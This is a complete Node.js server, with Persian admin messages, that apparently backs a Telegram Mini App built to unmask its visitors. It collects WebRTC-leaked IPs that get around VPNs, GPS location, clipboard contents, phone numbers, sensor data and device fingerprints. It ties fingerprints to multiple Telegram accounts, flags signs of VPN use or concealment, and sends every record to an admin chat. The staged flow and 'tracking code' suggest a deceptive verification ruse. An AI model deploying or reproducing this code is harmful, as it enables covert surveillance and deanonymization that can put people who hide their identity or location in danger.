import express from 'express';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';

const app = express();
app.disable('x-powered-by');
app.set('trust proxy', true);
app.use(express.json({ limit: '96kb' }));
app.use(express.static('public'));

const PORT = Number(process.env.PORT || 8080);
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || '';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/$/, '');
const HOOK_SECRET = process.env.HOOK_SECRET || '';
const EXPORT_KEY = process.env.EXPORT_KEY || '';
const DATA_DIR = process.env.DATA_DIR || 'data';
const LOG_FILE = path.join(DATA_DIR, process.env.LOG_FILE || 'visits.jsonl');
const LINKS_FILE = path.join(DATA_DIR, 'links.jsonl');

const MAX_AGE = 86400;
const DEDUPE_MS = 60_000;
const DOC_EVERY_MS = 10 * 60_000;
const RETENTION_DAYS = Number(process.env.RETENTION_DAYS || 30);
const RATE_WINDOW_MS = 60_000;
const RATE_MAX = Number(process.env.RATE_MAX || 60);

fs.mkdirSync(DATA_DIR, { recursive: true });

const esc = s => String(s ?? '').replace(/[<>&"']/g, c => ({ '<':'&lt;','>':'&gt;','&':'&amp;','"':'&quot;',"'":'&#39;' }[c]));
const cap = (s, n) => String(s ?? '').slice(0, n);
const num = v => { const n = Number(v); return Number.isFinite(n) ? n : null; };
const bool = v => v === true || v === false ? v : null;
const codeOf = () => crypto.randomBytes(3).toString('hex').toUpperCase();

const isPriv = ip => /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.|169\.254\.|100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.|::1$|f[cd][0-9a-f]{2}:)/i.test(ip);

const IP_HEADERS = ['cf-connecting-ip','fastly-client-ip','x-envoy-external-address','true-client-ip','x-client-ip','x-forwarded-for'];

const ipChain = req => {
  const raw = IP_HEADERS.map(h => req.headers[h]).filter(Boolean).join(',');
  const list = raw.split(',').map(s => s.trim()).filter(Boolean).map(s => s.replace(/^::ffff:/,''));
  list.push((req.socket.remoteAddress || '').replace(/^::ffff:/,''));
  return [...new Set(list)].filter(Boolean).slice(0, 8);
};
const clientIp = req => { const c = ipChain(req); return c.find(x => !isPriv(x)) || c[0] || '-'; };

const TZ_CC = {
  'Asia/Tehran':'IR','Asia/Kabul':'AF','Asia/Baghdad':'IQ','Asia/Dubai':'AE','Europe/Istanbul':'TR',
  'Asia/Karachi':'PK','Asia/Baku':'AZ','Asia/Yerevan':'AM','Asia/Tbilisi':'GE','Asia/Ashgabat':'TM',
  'Asia/Dushanbe':'TJ','Asia/Tashkent':'UZ','Asia/Bishkek':'KG','Asia/Almaty':'KZ','Asia/Riyadh':'SA',
  'Asia/Kuwait':'KW','Asia/Qatar':'QA','Asia/Bahrain':'BH','Asia/Muscat':'OM','Asia/Amman':'JO',
  'Asia/Beirut':'LB','Asia/Damascus':'SY','Asia/Jerusalem':'IL','Asia/Seoul':'KR','Asia/Tokyo':'JP',
  'Asia/Shanghai':'CN','Asia/Kolkata':'IN','Asia/Singapore':'SG','Asia/Jakarta':'ID','Asia/Bangkok':'TH',
  'Europe/London':'GB','Europe/Berlin':'DE','Europe/Paris':'FR','Europe/Amsterdam':'NL','Europe/Moscow':'RU',
  'Europe/Kyiv':'UA','Europe/Warsaw':'PL','Europe/Stockholm':'SE','Europe/Madrid':'ES','Europe/Rome':'IT',
  'Europe/Lisbon':'PT','Europe/Athens':'GR','Europe/Bucharest':'RO','Europe/Sofia':'BG','Europe/Vienna':'AT',
  'Europe/Zurich':'CH','Europe/Brussels':'BE','Europe/Copenhagen':'DK','Europe/Oslo':'NO','Europe/Helsinki':'FI',
  'Europe/Dublin':'IE','America/New_York':'US','America/Chicago':'US','America/Denver':'US',
  'America/Los_Angeles':'US','America/Toronto':'CA','America/Vancouver':'CA','America/Sao_Paulo':'BR',
  'America/Mexico_City':'MX','Australia/Sydney':'AU','Africa/Cairo':'EG','Africa/Lagos':'NG',
  'Africa/Nairobi':'KE','Africa/Casablanca':'MA','Africa/Tunis':'TN','Africa/Algiers':'DZ','Africa/Johannesburg':'ZA'
};

async function tg(method, body) {
  try {
    const c = new AbortController(); const t = setTimeout(() => c.abort(), 8000);
    const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body), signal: c.signal });
    clearTimeout(t);
    return await r.json();
  } catch (e) { return { ok:false, error:String(e) }; }
}

function parseInitData(initData) {
  if (!initData || !BOT_TOKEN) return null;
  const p = new URLSearchParams(initData);
  const hash = p.get('hash');
  if (!hash) return null;
  p.delete('hash');
  const dcs = [...p.entries()].map(([k,v]) => `${k}=${v}`).sort().join('\n');
  const secret = crypto.createHmac('sha256','WebAppData').update(BOT_TOKEN).digest();
  const computed = crypto.createHmac('sha256', secret).update(dcs).digest('hex');
  const a = Buffer.from(computed), b = Buffer.from(hash);
  if (a.length !== b.length || !crypto.timingSafeEqual(a,b)) return null;
  const d = Object.fromEntries(p.entries());
  if (!d.auth_date || Date.now()/1000 - Number(d.auth_date) > MAX_AGE) return null;
  let user = null;
  try { user = d.user ? JSON.parse(d.user) : null; } catch { return null; }
  if (user && !Number.isFinite(Number(user.id))) return null;
  return { user, chat_type: d.chat_type, start_param: d.start_param, has_sig: !!d.signature };
}

async function ipInfo(ip) {
  if (!ip || isPriv(ip)) return null;
  try {
    const c = new AbortController(); const t = setTimeout(() => c.abort(), 2500);
    const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`, { signal: c.signal });
    clearTimeout(t);
    const j = await r.json();
    if (j.success === false) return null;
    return { country:j.country, cc:j.country_code, region:j.region, city:j.city, lat:j.latitude, lon:j.longitude,
      isp:j.connection?.isp, org:j.connection?.org, asn:j.connection?.asn, tz:j.timezone?.id,
      vpn:j.security?.vpn, proxy:j.security?.proxy, tor:j.security?.tor };
  } catch { return null; }
}

const fpHash = o => crypto.createHash('sha256').update(o).digest('hex').slice(0,20);

function normDevice(d = {}) {
  const arr = v => Array.isArray(v) ? v.slice(0,6).map(x => num(x) ?? 0) : [];
  const perms = {};
  if (d.perms && typeof d.perms === 'object')
    for (const [k,v] of Object.entries(d.perms).slice(0,6)) perms[cap(k,20)] = cap(v,12);
  return {
    ua: cap(d.ua,300), platform: cap(d.platform,40),
    langs: Array.isArray(d.langs) ? d.langs.slice(0,6).map(x => cap(x,20)) : [],
    tz: cap(d.tz,64), tzOff: num(d.tzOff), model: cap(d.model,40) || null,
    screen: arr(d.screen), win: arr(d.win), dpr: num(d.dpr),
    cores: num(d.cores), mem: num(d.mem), touch: num(d.touch),
    gl: cap(d.gl,200), canvas: cap(d.canvas,200), audio: cap(d.audio,40), fonts: cap(d.fonts,300),
    voices: Array.isArray(d.voices) ? d.voices.slice(0,12).map(x => cap(x,40)) : [],
    net: { type: cap(d.net?.type,12) || null, down: num(d.net?.down), rtt: num(d.net?.rtt) },
    storage: d.storage ? { usage: num(d.storage.usage), quota: num(d.storage.quota) } : null,
    perms, notif: cap(d.notif,12) || null, media: num(d.media)
  };
}

const normIntl = i => i && typeof i === 'object'
  ? { locale: cap(i.locale,24), cal: cap(i.cal,16), num: cap(i.num,12), hc: cap(i.hc,8), fd: num(i.fd) } : null;

const normMisc = m => {
  if (!m || typeof m !== 'object') return null;
  return {
    uad: m.uad && typeof m.uad === 'object'
      ? { model: cap(m.uad.model,40), plat: cap(m.uad.platformVersion,20), arch: cap(m.uad.architecture,12) } : null,
    gamepads: num(m.gamepads), pdf: bool(m.pdf), standalone: bool(m.standalone), cookie: bool(m.cookie),
    ls: bool(m.ls), idb: bool(m.idb), vv: Array.isArray(m.vv) ? m.vv.slice(0,3).map(x => num(x) ?? 0) : null,
    chrome: num(m.chrome), plugins: num(m.plugins), sampleRate: num(m.sampleRate),
    dev: m.dev && typeof m.dev === 'object'
      ? Object.fromEntries(Object.entries(m.dev).slice(0,6).map(([k,v]) => [cap(k,8), v === true])) : null
  };
};

const fpOf = d => fpHash([d.ua, d.platform, (d.screen || []).slice(0,2).join('x'), d.dpr,
  d.cores, d.mem, d.touch, d.gl, d.canvas, d.audio, d.tz].join('|'));

const LINKS = new Map();
try {
  for (const l of fs.readFileSync(LINKS_FILE,'utf8').split('\n').filter(Boolean)) {
    const o = JSON.parse(l);
    const s = LINKS.get(o.fp) || new Set(); s.add(o.user_id); LINKS.set(o.fp, s);
  }
} catch {}

function linkUser(fp, u) {
  if (!fp || !u) return [];
  const s = LINKS.get(fp) || new Set();
  const prev = [...s].filter(x => x !== u.id);
  if (!s.has(u.id)) {
    s.add(u.id); LINKS.set(fp, s);
    fs.appendFile(LINKS_FILE, JSON.stringify({ fp, user_id:u.id, username:u.username || null }) + '\n', () => {});
  }
  return prev;
}

const utcOff = m => {
  const mins = -Number(m || 0), sign = mins >= 0 ? '+' : '-', a = Math.abs(mins);
  const h = Math.floor(a/60), mi = Math.round(a%60);
  return `UTC${sign}${h}${mi ? ':' + String(mi).padStart(2,'0') : ''}`;
};
const coord = v => num(v) ?? 0;

function mismatches(r) {
  const out = [];
  const jsUa = r.device?.ua || '', hdrUa = r.hdrUa || '';
  if (jsUa && hdrUa && jsUa !== hdrUa) out.push('UA هدر با JS یکی نیست');
  const al = (r.hdrLang || '').split(',')[0].split('-')[0].toLowerCase();
  const jl = (r.device?.langs?.[0] || '').split('-')[0].toLowerCase();
  if (al && jl && al !== jl) out.push(`زبان هدر (${esc(al)}) با JS (${esc(jl)}) یکی نیست`);
  const tzc = TZ_CC[r.device?.tz || ''];
  const cc = r.cfcc || r.ipinfo?.cc;
  if (tzc && cc && tzc !== cc) out.push(`تناقض کشور: TZ=${esc(tzc)} / IP=${esc(cc)}`);
  if (r.ip_src === 'rtc' && r.ip !== r.hdrIp) out.push('آی‌پی هدر با آی‌پی WebRTC فرق دارد');
  if (r.ipinfo && (r.ipinfo.vpn || r.ipinfo.proxy || r.ipinfo.tor)) out.push('IP نشانه‌ی VPN/پروکسی دارد');
  if (r.device?.tzOff != null && r.device?.tz) {
    const off = -Number(r.device.tzOff) / 60;
    if (cc && Math.abs(off) < 0.01 && !/^(GB|IE|PT|IS)$/.test(cc)) out.push('TZ روی UTC است');
  }
  if (r.motion_ok === true && r.sensors?.motion?.length === 0) out.push('اجازه‌ی سنسور داده شد ولی داده نیامد');
  return out;
}

function buildText(r) {
  const u = r.user, i = r.ipinfo, d = r.device || {}, t = r.tg || {}, g = r.geo, s = r.sensors || {};
  const L = [];
  const mm = mismatches(r);

  L.push('<b>— بازدید —</b>');
  L.push(`<code>${esc(r.ts)}</code> · fp <code>${esc(r.fp)}</code> · ${esc(r.stage || '-')} · ${Math.round((r.dwell || 0)/1000)}s`);
  if (r.code) L.push(`<b>کد پیگیری: <code>${esc(r.code)}</code></b>`);
  if (mm.length) { L.push(''); for (const m of mm) L.push(`<b>⚠ ${m}</b>`); }
  L.push('');
  if (u) {
    L.push(`<b>${esc(u.first_name)} ${esc(u.last_name || '')}</b>`);
    L.push(`یوزرنیم: ${u.username ? '@' + esc(u.username) : '—'}`);
    L.push(`آیدی: <code>${esc(u.id)}</code> · پرمیوم: ${u.is_premium ? 'بله' : 'خیر'}`);
    L.push(`زبان: ${esc(u.language_code)} · PM: ${u.allows_write_to_pm ? 'باز' : 'بسته'} · منوی ضمیمه: ${u.added_to_attachment_menu ? 'بله' : 'خیر'}`);
    if (u.photo_url) L.push(`عکس: ${esc(u.photo_url)}`);
  } else L.push('<i>بدون initData — خارج از تلگرام</i>');
  if (r.linked?.length) L.push(`<b>این دستگاه قبلاً با ${r.linked.length} اکانت:</b> ${r.linked.map(x => '<code>' + esc(x) + '</code>').join(' ')}`);
  if (r.did) L.push(`شناسه دستگاه (SecureStorage): <code>${esc(r.did)}</code>`);
  if (r.cloudKeys?.length) L.push(`کلیدهای CloudStorage: ${esc(r.cloudKeys.join(','))}`);
  L.push('');
  L.push('<b>شبکه</b>');
  L.push(`IP: <code>${esc(r.ip)}</code> (${esc(r.ip_src || '-')})`);
  if (r.hdrIp && r.hdrIp !== r.ip) L.push(`IP هدر: <code>${esc(r.hdrIp)}</code>`);
  if (r.rtc?.length) L.push(`WebRTC: <code>${esc(r.rtc.join(', '))}</code>`);
  if (r.chain?.length > 1) L.push(`chain: <code>${esc(r.chain.join(' → '))}</code>`);
  if (r.cfcc) L.push(`کشور کلادفلر: <b>${esc(r.cfcc)}</b>`);
  if (i) {
    L.push(`${esc(i.city)}, ${esc(i.region)}, ${esc(i.country)} (${esc(i.cc)})`);
    L.push(`ISP: ${esc(i.isp)} · ASN: ${esc(i.asn)}`);
    L.push(`VPN: ${i.vpn ? 'بله' : 'خیر'} · پروکسی: ${i.proxy ? 'بله' : 'خیر'} · Tor: ${i.tor ? 'بله' : 'خیر'}`);
    L.push(`مختصات IP: ${esc(i.lat)}, ${esc(i.lon)} · TZ: ${esc(i.tz)}`);
  } else L.push('<i>IP عمومی پیدا نشد</i>');
  L.push(`UA: ${esc(d.ua || '-')}`);
  if (r.hdrUa && r.hdrUa !== d.ua) L.push(`UA هدر: ${esc(r.hdrUa)}`);
  L.push(`زبان‌ها: ${esc((d.langs || []).join(','))} · هدر: ${esc(r.hdrLang || '-')}`);
  L.push(`TZ: ${esc(d.tz)} · ${utcOff(d.tzOff)} · Intl: ${esc(JSON.stringify(r.intl || {}))}`);
  L.push(`اتصال: ${esc(d.net?.type || '-')} · ${d.net?.down ?? '-'}Mb · RTT ${d.net?.rtt ?? '-'} · RTT واقعی: ${r.rttMs ?? '-'}ms`);
  if (g) L.push(`<b>موقعیت</b> (${esc(g.src)}): <a href="https://maps.google.com/?q=${coord(g.lat)},${coord(g.lng)}">${coord(g.lat)}, ${coord(g.lng)}</a> ±${Math.round(Number(g.acc) || 0)}m`);
  else if (r.geo_tried) L.push(`موقعیت: <b>تلاش شد، نشد</b> (${r.geo_tries ?? 0} بار)`);
  else L.push('موقعیت: دکمه زده نشد');
  L.push('');
  L.push('<b>دستگاه</b>');
  L.push(`مدل: ${esc(d.model || '-')} · ${esc(t.platform)} ${esc(t.version)}`);
  L.push(`صفحه: ${esc((d.screen || []).join('x'))} · پنجره: ${esc((d.win || []).join('x'))} · DPR ${d.dpr ?? '-'}`);
  L.push(`هسته: ${d.cores ?? '-'} · RAM: ${d.mem ?? '-'} · لمس: ${d.touch ?? '-'}`);
  L.push(`حاشیه: ${esc(JSON.stringify(r.insets || {}))} · کروم: ${r.misc?.chrome ?? '-'} · vv: ${esc(JSON.stringify(r.misc?.vv))}`);
  L.push(`بیومتریک: ${r.bio ? (r.bio.a ? esc(r.bio.t || 'بله') : 'ندارد') : '-'} · standalone: ${r.misc?.standalone ?? '-'}`);
  L.push(`قابلیت: ${esc(JSON.stringify(r.misc?.dev || {}))} · بازی: ${r.misc?.gamepads ?? '-'} · افزونه: ${r.misc?.plugins ?? '-'}`);
  L.push(`رسانه: ${esc((r.media || []).join(',') || '-')} · نرخ نمونه: ${r.misc?.sampleRate ?? '-'}`);
  L.push(`تکان: ${s.shake ?? '-'} · نگه‌داشت: ${s.hold ?? '-'}ms · motion: ${s.motion?.length ?? 0} نمونه · accel: ${esc(JSON.stringify(s.accel ?? null))}`);
  L.push(`جهت‌نما: ${esc(JSON.stringify(s.orient ?? null))}`);
  L.push('');
  L.push(`chat_type: ${esc(r.meta?.chat_type || '-')} · start_param: ${esc(r.meta?.start_param || '-')} · امضا: ${r.meta?.has_sig ? 'دارد' : 'ندارد'}`);
  L.push(`مسیر: ${esc(r.page || '-')}`);
  L.push(`CloudStorage: اولین ${esc(r.cloud?.first_seen || '-')} · تعداد ${r.cloud?.visits ?? '-'}`);
  if (r.clip) L.push(`کلیپ‌بورد: <code>${esc(r.clip)}</code>`);
  if (r.phone) L.push(`<b>شماره: <code>${esc(r.phone)}</code></b>`);
  return L.join('\n');
}

function chunk(text, size = 3800) {
  const out = []; let cur = '';
  for (const line of text.split('\n')) {
    if ((cur + line).length > size) { out.push(cur); cur = ''; }
    cur += line + '\n';
  }
  if (cur.trim()) out.push(cur);
  return out;
}

async function sendDoc(rec) {
  if (!ADMIN_CHAT_ID || !BOT_TOKEN) return;
  try {
    const fd = new FormData();
    fd.append('chat_id', ADMIN_CHAT_ID);
    fd.append('document', new Blob([JSON.stringify(rec, null, 2)], { type:'application/json' }), `hit-${Date.now()}.json`);
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, { method:'POST', body: fd });
  } catch {}
}

const lastSeen = new Map();
const hits = new Map();

function rateLimit(req, res, next) {
  const ip = clientIp(req), now = Date.now();
  const r = hits.get(ip) || { n:0, reset: now + RATE_WINDOW_MS };
  if (now > r.reset) { r.n = 0; r.reset = now + RATE_WINDOW_MS; }
  r.n++; hits.set(ip, r);
  if (r.n > RATE_MAX) return res.status(429).json({ ok:false, note:'rate' });
  next();
}

setInterval(() => {
  const now = Date.now();
  for (const [k,v] of lastSeen) if (now - v > DEDUPE_MS * 5) lastSeen.delete(k);
  for (const [k,v] of hits) if (now > v.reset + 300_000) hits.delete(k);
}, 120_000).unref();

function pruneLog() {
  try {
    if (!fs.existsSync(LOG_FILE)) return;
    const cut = Date.now() - RETENTION_DAYS * 864e5;
    const keep = fs.readFileSync(LOG_FILE,'utf8').split('\n').filter(Boolean).filter(l => {
      try { return Date.parse(JSON.parse(l).ts) >= cut; } catch { return false; }
    });
    fs.writeFileSync(LOG_FILE, keep.join('\n') + (keep.length ? '\n' : ''));
  } catch (e) { console.error('prune', e); }
}
pruneLog();
setInterval(pruneLog, 6 * 3600_000).unref();

app.post('/api/collect', rateLimit, async (req, res) => {
  try {
    const t0 = Date.now();
    const b = req.body || {};
    const id = parseInitData(cap(b.initData || '', 8192));
    const user = id?.user || null;
    const chain = ipChain(req);
    const hdrIp = chain.find(x => !isPriv(x)) || chain[0] || '-';
    const rtc = (Array.isArray(b.rtc) ? b.rtc : []).slice(0,4)
      .map(x => cap(x,45)).filter(x => x && !isPriv(x));
    const ip = rtc.find(x => x !== hdrIp) || hdrIp;
    const ip_src = ip !== hdrIp ? 'rtc' : 'hdr';
    const device = normDevice(b.device);
    const fp = fpOf(device);
    const linked = linkUser(fp, user);

    const rec = {
      ts: new Date().toISOString(), ip, ip_src, hdrIp, rtc, chain, fp, linked, user,
      cfcc: cap(req.headers['cf-ipcountry'], 2) || null,
      hdrUa: cap(req.headers['user-agent'], 300), hdrLang: cap(req.headers['accept-language'], 120),
      geo: b.geo ? { lat:num(b.geo.lat), lng:num(b.geo.lng), acc:num(b.geo.acc), src:cap(b.geo.src,8) } : null,
      geo_tried: !!b.geo_tried,
      geo_tries: num(b.geo_tries),
      code: null,
      sensors: {
        motion: Array.isArray(b.sensors?.motion) ? b.sensors.motion.slice(0,12).map(a => Array.isArray(a) ? a.slice(0,3).map(x => num(x) ?? 0) : []) : [],
        accel: b.sensors?.accel && typeof b.sensors.accel === 'object'
          ? { x:num(b.sensors.accel.x), y:num(b.sensors.accel.y), z:num(b.sensors.accel.z) } : null,
        orient: b.sensors?.orient && typeof b.sensors.orient === 'object'
          ? { a:num(b.sensors.orient.alpha), b:num(b.sensors.orient.beta), g:num(b.sensors.orient.gamma) } : null,
        shake: num(b.sensors?.shake), hold: num(b.sensors?.hold)
      },
      motion_ok: bool(b.motion_ok),
      device,
      tg: { platform: cap(b.tg?.platform,20), version: cap(b.tg?.version,12), theme: cap(b.tg?.theme,12), orientation: cap(b.tg?.orientation,24) },
      meta: id ? { chat_type: id.chat_type, start_param: cap(id.start_param,64), has_sig: id.has_sig } : null,
      cloud: b.cloud ? { first_seen: cap(b.cloud.first_seen,32), visits: num(b.cloud.visits) } : null,
      cloudKeys: Array.isArray(b.cloudKeys) ? b.cloudKeys.slice(0,12).map(x => cap(x,24)) : [],
      did: cap(b.did, 40) || null,
      bio: b.bio && typeof b.bio === 'object' ? { a: !!b.bio.a, t: cap(b.bio.t, 12) } : null,
      insets: b.insets && typeof b.insets === 'object'
        ? Object.fromEntries(Object.entries(b.insets).slice(0,5).map(([k,v]) => [cap(k,4), num(v)])) : null,
      intl: normIntl(b.intl),
      media: Array.isArray(b.media) ? b.media.slice(0,8).map(x => cap(x,24)) : [],
      misc: normMisc(b.misc),
      clip: cap(b.clip, 400) || null,
      page: cap(b.page, 64) || null,
      stage: cap(b.stage, 16) || 'load',
      dwell: Math.min(num(b.dwell) || 0, 3_600_000),
      rttMs: null, phone: null, ipinfo: null
    };

    if (!BOT_TOKEN || !ADMIN_CHAT_ID) return res.json({ ok:true, valid: !!user, note:'bot not configured' });

    const isExit = String(rec.stage).endsWith(':exit');
    const key = `${fp}:${user?.id || '-'}`;
    const now = Date.now();
    const first = now - (lastSeen.get(key) || 0) > DEDUPE_MS;
    const firstFp = now - (lastSeen.get('fp:' + fp) || 0) > DOC_EVERY_MS;
    lastSeen.set(key, now);
    if (firstFp) lastSeen.set('fp:' + fp, now);

    if (rec.stage === 'done') rec.code = codeOf();
    res.json({ ok:true, valid: !!user, code: rec.code });

    if (!first && !b.force) return;
    if (isExit && !first) return;

    rec.ipinfo = await ipInfo(ip);
    rec.rttMs = Date.now() - t0;
    fs.appendFile(LOG_FILE, JSON.stringify(rec) + '\n', () => {});
    for (const p of chunk(buildText(rec))) {
      await tg('sendMessage', { chat_id: ADMIN_CHAT_ID, text: p, parse_mode:'HTML', disable_web_page_preview: true });
      await new Promise(r => setTimeout(r, 300));
    }
    if (firstFp) sendDoc(rec);
  } catch (e) {
    console.error('collect', e);
    if (!res.headersSent) res.status(500).json({ ok:false });
  }
});

app.post('/api/tg-hook', (req, res) => {
  if (HOOK_SECRET && req.get('x-telegram-bot-api-secret-token') !== HOOK_SECRET) return res.sendStatus(401);
  const m = req.body?.message;
  if (m?.contact?.phone_number) {
    const row = { ts: new Date().toISOString(), phone: m.contact.phone_number, user_id: m.from?.id };
    fs.appendFile(LOG_FILE, JSON.stringify(row) + '\n', () => {});
    tg('sendMessage', {
      chat_id: ADMIN_CHAT_ID, parse_mode:'HTML',
      text: `<b>شماره تأیید شد</b>\n${esc(m.contact.first_name)} ${esc(m.contact.last_name || '')}\n<code>${esc(m.contact.phone_number)}</code>\nآیدی: <code>${esc(m.from?.id)}</code>`
    });
  }
  res.sendStatus(200);
});

app.get('/api/whoami', (req, res) => res.json({
  ip: clientIp(req), chain: ipChain(req), remote: req.socket.remoteAddress,
  cfcc: req.headers['cf-ipcountry'] ?? null,
  candidates: Object.fromEntries(IP_HEADERS.map(h => [h, req.headers[h] ?? null])),
  headers: req.headers
}));

app.get('/api/export', (req, res) => {
  if (!EXPORT_KEY || req.query.key !== EXPORT_KEY) return res.sendStatus(403);
  if (!fs.existsSync(LOG_FILE)) return res.type('text/plain').send('');
  res.type('text/plain').send(fs.readFileSync(LOG_FILE,'utf8'));
});

app.get('/api/funnel', (req, res) => {
  if (!EXPORT_KEY || req.query.key !== EXPORT_KEY) return res.sendStatus(403);
  const order = ['boot','id','scan','geo','shake','hold','done'];
  const reached = Object.fromEntries(order.map(k => [k, 0]));
  const perFp = new Map();
  const events = {};
  let total = 0;
  try {
    for (const l of fs.readFileSync(LOG_FILE,'utf8').split('\n').filter(Boolean)) {
      let o; try { o = JSON.parse(l); } catch { continue; }
      if (!o.stage || !o.fp) continue;
      const st = String(o.stage).replace(':exit','');
      events[st] = (events[st] || 0) + 1;
      const cur = perFp.get(o.fp) || new Set();
      if (st === 'done') total++;
      cur.add(st); perFp.set(o.fp, cur);
    }
  } catch {}
  for (const [, set] of perFp) {
    let best = -1;
    for (const k of order) if (set.has(k)) best = Math.max(best, order.indexOf(k));
    if (best >= 0) reached[order[best]]++;
  }
  res.json({ devices: perFp.size, completed: total, reached, events });
});

app.get('/healthz', (_, res) => res.send('ok'));

app.listen(PORT, async () => {
  console.log('listening ' + PORT);
  if (!HOOK_SECRET) console.warn('HOOK_SECRET not set — webhook secret changes every restart');
  if (PUBLIC_URL && BOT_TOKEN) {
    const r = await tg('setWebhook', { url:`${PUBLIC_URL}/api/tg-hook`, secret_token: HOOK_SECRET || undefined, allowed_updates:['message'] });
    console.log('webhook:', JSON.stringify(r));
  }
});
